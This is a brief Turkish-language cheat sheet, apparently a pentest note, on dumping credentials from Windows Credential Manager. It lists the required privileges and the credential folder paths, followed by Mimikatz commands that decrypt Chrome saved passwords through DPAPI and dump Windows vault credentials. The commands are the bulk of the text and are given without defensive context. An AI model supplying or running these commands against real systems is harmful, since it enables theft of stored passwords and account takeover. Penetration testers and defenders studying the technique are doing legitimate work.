# Windows Credential Manager

## Temel Komutlar
```cmd
Need Privileges:
  SeDebugPrivilege
  Local Administrator
  SYSTEM

%AppData%\Microsoft\Credentials
%LocalAppData%\Microsoft\Credentials
```

## Döküm Teknikleri (Dump)
```powershell
Web Passwords:
privilege::debug
dpapi::chrome /in:"C:\path\to\Login Data"

Windows Data:
vault::list
vault::cred /patch
```
